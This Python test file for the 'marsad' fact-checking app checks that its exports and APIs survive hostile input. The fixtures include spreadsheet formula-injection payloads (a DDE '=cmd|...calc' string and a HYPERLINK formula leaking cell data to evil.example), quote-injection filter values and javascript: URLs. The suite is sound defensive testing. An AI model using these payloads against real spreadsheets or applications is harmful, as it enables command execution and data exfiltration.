"""مدخلات عدائية ومعطوبة من جولة الفحص: حقن المعادلات، الملفات التالفة، الأرقام الضخمة، السباقات، والأحمال."""

from __future__ import annotations

import io
import threading
import time
from zoneinfo import ZoneInfo

import pytest

NASTY = ["=cmd|'/c calc'!A1 ادعاء خطير جدا 😀🔥", "+SUM(1,2) خبر عن الحكومة اليوم", "-2+3 ادعاء بالأرقام ٣٤٥",
         "@SUM(A1) هذا ادعاء طويل", "\t=1+1 يبدأ بجدولة", '=HYPERLINK("http://evil.example/?x="&A1,"انقر هنا") رابط']


# ---------- 1 و2: حقن المعادلات ----------

def test_xlsx_and_csv_never_hold_formulas():
    from openpyxl import load_workbook

    from marsad.core import exports as ex

    ctx = ex.Ctx(tz=ZoneInfo("Asia/Amman"))
    rows = [{"t": s, "n": -5, "f": -2.5, "x": "نص\x00فيه\x07تحكم\ud800"} for s in NASTY]
    t = ex.Table("=عنوان", [("t", "=النص"), ("n", "رقم"), ("f", "كسر"), ("x", "تحكم")], rows)
    wb = load_workbook(io.BytesIO(ex.render(t, "xlsx", ctx)))
    ws = wb.active
    cells = [c for row in ws.iter_rows() for c in row if c.value is not None]
    assert cells and all(c.data_type != "f" for c in cells)
    texts = {c.value for c in cells if isinstance(c.value, str)}
    assert set(NASTY) <= texts  # النص كما هو، نصًا لا معادلة
    nums = [c.value for c in cells if c.data_type == "n"]
    assert -5 in nums and -2.5 in nums  # الأرقام الحقيقية أرقام
    assert "نصفيهتحكم" in texts
    raw = ex.render(t, "csv", ctx).decode("utf-8-sig")
    import csv

    data = list(csv.reader(io.StringIO(raw)))
    flat = [c for r in data for c in r]
    assert all(not c.startswith(("=", "+", "@", "\t")) and not (c.startswith("-") and not c.lstrip("-").replace(".", "").isdigit())
               for c in flat if c)
    assert "'=cmd|'/c calc'!A1 ادعاء خطير جدا 😀🔥" in flat and "-5" in flat
    # Word وعرض الطباعة لا ينكسران بمحارف التحكم
    assert ex.render(t, "docx", ctx)[:2] == b"PK"


def test_claims_export_endpoints_are_safe(admin):
    from openpyxl import load_workbook

    for s in NASTY:
        assert admin.post("/api/claims", json={"text": s, "speaker": "=2+2", "tags": ["=x", "😀"]}).status_code == 200
    r = admin.get("/api/export/claims?fmt=xlsx")
    ws = load_workbook(io.BytesIO(r.content)).active
    assert all(c.data_type != "f" for row in ws.iter_rows() for c in row)
    for url in ("/api/claims/export/csv", "/api/export/claims?fmt=csv"):
        body = admin.get(url).content.decode("utf-8-sig")
        assert "\n=" not in body and ",=" not in body and ",+" not in body and ",@" not in body
    # الرموز التعبيرية محفوظة في الادّعاء
    assert any("😀🔥" in c["text"] for c in admin.get("/api/claims").json())


def test_case_money_and_timeline_xlsx_safe(admin):
    from openpyxl import load_workbook

    cid = admin.post("/api/cases", json={"title": "=1+1 تحقيق 😀", "summary": "x"}).json()["id"]
    admin.post(f"/api/cases/{cid}/records", json={"kind": "money", "amount": -150000, "date": "2024-05-01",
                                                  "data": {"from": "=evil()", "to": "@x", "currency": "دينار", "purpose": "+1"}})
    admin.post(f"/api/cases/{cid}/records", json={"kind": "event", "date": "2024-05-02", "data": {"title": "=HYPERLINK(1)", "detail": "-x"}})
    for part in ("money", "timeline"):
        r = admin.get(f"/api/export/case/{cid}/{part}?fmt=xlsx")
        assert r.status_code == 200, r.text
        wb = load_workbook(io.BytesIO(r.content))
        assert all(len(ws.title) <= 31 for ws in wb.worksheets)
        assert all(c.data_type != "f" for ws in wb.worksheets for row in ws.iter_rows() for c in row)
    wb = load_workbook(io.BytesIO(admin.get(f"/api/export/case/{cid}/timeline?fmt=xlsx").content))
    heads = [c.value for c in wb.active[3]]
    assert "الحدث" in heads and "التفاصيل" not in heads and wb.active.title == "الخط الزمني"


def test_print_view_saves_no_copy(admin):
    from marsad.core.paths import ensure_storage

    admin.get("/api/export/claims?fmt=print")
    admin.get("/api/export/claims?fmt=text")
    assert not any(ensure_storage().claims.iterdir())


# ---------- 5: استيراد كبير ----------

def test_import_many_rows_is_fast_and_outlets_page(admin):
    n = 2000
    csv_text = "الجهة,الرابط\n" + "\n".join(f"جهة {i},https://site{i}.example.com/feed.xml" for i in range(n))
    t = time.time()
    r = admin.post("/api/sources/import/file", data={"text": csv_text})
    took = time.time() - t
    assert r.status_code == 200, r.text
    assert r.json()["added"] == n and took < 60, took
    r = admin.post("/api/sources/import/file", data={"text": csv_text})  # المرة الثانية: كلها مكررة
    assert r.json()["added"] == 0 and r.json()["skipped"] == n
    page = admin.get("/api/outlets?limit=50&offset=10&fields=summary")
    assert page.status_code == 200 and len(page.json()) == 50 and int(page.headers["x-total-count"]) == n
    assert set(page.json()[0]) == {"id", "name", "kind", "country", "website"}
    full = admin.get("/api/outlets").json()
    assert len(full) == n and full[0]["sources"] and "items" in full[0]


# ---------- 6 و7 و17: ملفات معطوبة ----------

def test_import_bad_files_get_plain_messages(admin):
    import os

    cases = [
        (("a.xlsx", b"PK\x03\x04" + os.urandom(300)), "الملف تالف أو ليس ملف Excel صحيحًا"),
        (("x.csv", os.urandom(4000)), "ليس جدولًا نصيًا"),
        (("h.csv", "الرابط,الجهة\n".encode()), "الملف لا يحتوي صفوفًا"),
    ]
    for f, want in cases:
        r = admin.post("/api/sources/import/preview", files={"file": f})
        assert r.status_code == 422 and want in r.json()["detail"], r.text
    r = admin.post("/api/sources/import/preview", files={"file": ("n.csv", "الرابط,الجهة\nhttps://a.example.com,جهة\x00 أ\x01\n".encode())})
    assert r.status_code == 200 and r.json()["rows"][0]["outlet"] == "جهة أ"


def test_case_document_errors_are_plain(admin):
    cid = admin.post("/api/cases", json={"title": "تحقيق ملفات", "summary": "x"}).json()["id"]
    r = admin.post(f"/api/cases/{cid}/documents", files=[("files", ("bad.pdf", b"%PDF-1.4 broken")),
                                                         ("files", ("bad.docx", b"PK\x03\x04broken"))])
    assert r.status_code == 200, r.text
    docs = admin.get(f"/api/cases/{cid}").json().get("documents") or admin.get(f"/api/cases/{cid}/documents").json()
    errs = [d.get("error", "") for d in docs if d.get("status") == "failed"]
    assert errs and all("Error" not in e and "BadZip" not in e and "تالف" in e for e in errs), docs


def test_case_upload_too_many_files(admin):
    cid = admin.post("/api/cases", json={"title": "تحقيق كثير", "summary": "x"}).json()["id"]
    r = admin.post(f"/api/cases/{cid}/documents", files=[("files", (f"{i}.txt", f"نص {i}".encode())) for i in range(51)])
    assert r.status_code == 422 and "50" in r.json()["detail"]


def test_stuck_document_is_recovered(admin):
    from marsad.api.cases import _process
    from marsad.db import get_db
    from marsad.models.cases import CaseDocument

    cid = admin.post("/api/cases", json={"title": "تحقيق عالق", "summary": "x"}).json()["id"]
    admin.post(f"/api/cases/{cid}/documents", files=[("files", ("a.txt", "نص عادي عن العقد".encode()))])
    db = next(get_db())
    d = db.query(CaseDocument).filter_by(case_id=cid).one()
    d.status = "processing"
    db.commit()
    import marsad.cases.core as core

    orig = core.process_document
    core.process_document = lambda *a, **k: (_ for _ in ()).throw(RuntimeError("boom"))
    try:
        _process(cid, [d.id])
    finally:
        core.process_document = orig
    db.refresh(d)
    assert d.status == "failed" and "RuntimeError" not in d.error and "أعد القراءة" in d.error
    db.close()


# ---------- 8 و9: تواريخ وأرقام ضخمة ----------

@pytest.mark.parametrize("q", ["from=9999-12-31", "to=9999-12-31", "from=0001-01-01", "from=abc", "to=2026-13-40"])
def test_export_period_extremes(admin, q):
    r = admin.get(f"/api/export/claims?fmt=json&{q}")
    assert r.status_code == 422 and "2026-12-01" in r.json()["detail"]


@pytest.mark.parametrize("url", ["/api/claims/99999999999999999999", "/api/cases/99999999999999999999",
                                 "/api/items/9223372036854775808", "/api/export/claim/99999999999999999999?fmt=json"])
def test_huge_ids_are_404(admin, url):
    assert admin.get(url).status_code == 404


# ---------- 10: الإدخال الذكي ----------

def test_intake_detect_edge_cases(admin):
    for body in ("[1,2]", '"نص"', "123", "null"):
        r = admin.post("/api/intake/detect", content=body, headers={"content-type": "application/json"})
        assert r.status_code in (200, 422) and r.status_code != 500
        if body != "null":
            assert r.status_code == 422
    r = admin.post("/api/intake/detect", content='{"text": "\\ud800 نص فيه نصف زوج منفرد طويل بما يكفي"}',
                   headers={"content-type": "application/json"})
    assert r.status_code == 200
    r = admin.post("/api/intake/detect", files={"file": ("a.txt", b"x")}, data={"size": "abc"})
    assert r.status_code == 422
    r = admin.post("/api/intake/detect", files={"file": ("a.txt", b"x")}, data={"size": "-5"})
    assert r.status_code == 422
    r = admin.post("/api/intake/detect", files={"file": ("empty.pdf", b"")})
    assert r.status_code == 200 and r.json()["actions"] == [] and "فارغ" in r.json()["label"]
    big = "خبر عاجل عن الأسعار " * 30000
    r = admin.post("/api/intake/detect", json={"text": big})
    j = r.json()
    assert r.status_code == 200 and j["truncated"] and len(j["parsed"]["clean"]) <= 20000 and j["parsed"]["truncated"]


# ---------- 13 و14: المرشّحات والمدخلات ----------

def test_like_wildcards_and_filters(admin):
    admin.post("/api/claims", json={"text": "ادعاء أول عن الوقود والأسعار"})
    admin.post("/api/claims", json={"text": "ادعاء ثان عن a_b في النص"})
    assert len(admin.get("/api/claims", params={"q": "_"}).json()) <= 1
    assert admin.get("/api/claims", params={"status": 'new" OR status = "x'}).status_code == 422
    assert admin.get("/api/claims", params={"limit": -5}).status_code == 200
    assert admin.get("/api/items", params={"status": "bogus"}).status_code == 422
    from marsad.search import eq

    assert eq("status", 'a" OR x = "b') == 'status = "a\\" OR x = \\"b"'


def test_outlet_and_evidence_validation(admin):
    bad = [{"name": "   "}, {"name": "x", "kind": "evil"}, {"name": "x", "website": "javascript:alert(1)"},
           {"name": "x", "website": "ftp://a.com"}]
    for b in bad:
        r = admin.post("/api/outlets", json=b)
        assert r.status_code == 422 and isinstance(r.json()["detail"], str), r.text
    r = admin.post("/api/outlets", json={"name": "  جهة\x00 نظيفة  ", "website": "example.com"})
    assert r.status_code == 200 and r.json()["name"] == "جهة نظيفة" and r.json()["website"].startswith("https://")
    cid = admin.post("/api/claims", json={"text": "ادعاء يحتاج دليلًا واضحًا"}).json()["id"]
    r = admin.post(f"/api/claims/{cid}/evidence", json={"kind": "link", "url": "javascript:alert(1)"})
    assert r.status_code == 422 and "http" in r.json()["detail"]
    r = admin.post(f"/api/claims/{cid}/evidence", json={"kind": "bogus"})
    assert r.status_code == 422
    r = admin.post("/api/claims", json={"text": "ادعاء\x00 فيه محرف صفري طويل"})
    assert r.status_code == 200 and "\x00" not in r.json()["text"]


# ---------- 18: أسماء الملفات ----------

def test_attachment_header_has_ascii_fallback():
    from marsad.core import naming

    h = naming.attachment("تصدير - الادعاءات - ab12cd34 - 2026-12-08.xlsx")["Content-Disposition"]
    assert 'filename="ab12cd34-2026-12-08.xlsx"' in h and "filename*=UTF-8''" in h
    assert h.encode("latin-1")


# ---------- 19 و20: القاعدة والسباقات ----------

def test_sqlite_wal_and_busy_timeout(app_env):
    import os

    from marsad.db import init_engine

    url = os.environ["MARSAD_DATABASE_URL"]
    if not url.startswith("sqlite"):
        pytest.skip("SQLite فقط")
    e = init_engine(url)
    with e.connect() as c:
        assert c.exec_driver_sql("PRAGMA journal_mode").scalar() == "wal"
        assert c.exec_driver_sql("PRAGMA busy_timeout").scalar() == 30000
        c.rollback()
        c.connection.dbapi_connection.execute("BEGIN")  # معاملة يتيمة على الاتصال
    with e.begin() as c:  # لا «cannot start a transaction within a transaction»
        c.exec_driver_sql("SELECT 1")


def test_parallel_setup_creates_one_admin(make_client):
    from tests.conftest import ADMIN

    clients = [make_client() for _ in range(4)]
    codes = []

    def go(c, i):
        codes.append(c.post("/api/setup", json={**ADMIN, "email": f"a{i}@example.com"}).status_code)

    ts = [threading.Thread(target=go, args=(c, i)) for i, c in enumerate(clients)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    assert sorted(codes) == [200, 409, 409, 409]
    from marsad.db import get_db
    from marsad.models import User

    db = next(get_db())
    assert db.query(User).count() == 1
    db.close()


def test_request_body_limit(admin, monkeypatch):
    import marsad.main as m

    r = admin.post("/api/intake/detect", content=b"{}", headers={"content-type": "application/json",
                                                                 "content-length": str(m.MAX_REQUEST_BYTES + 1)})
    assert r.status_code == 413

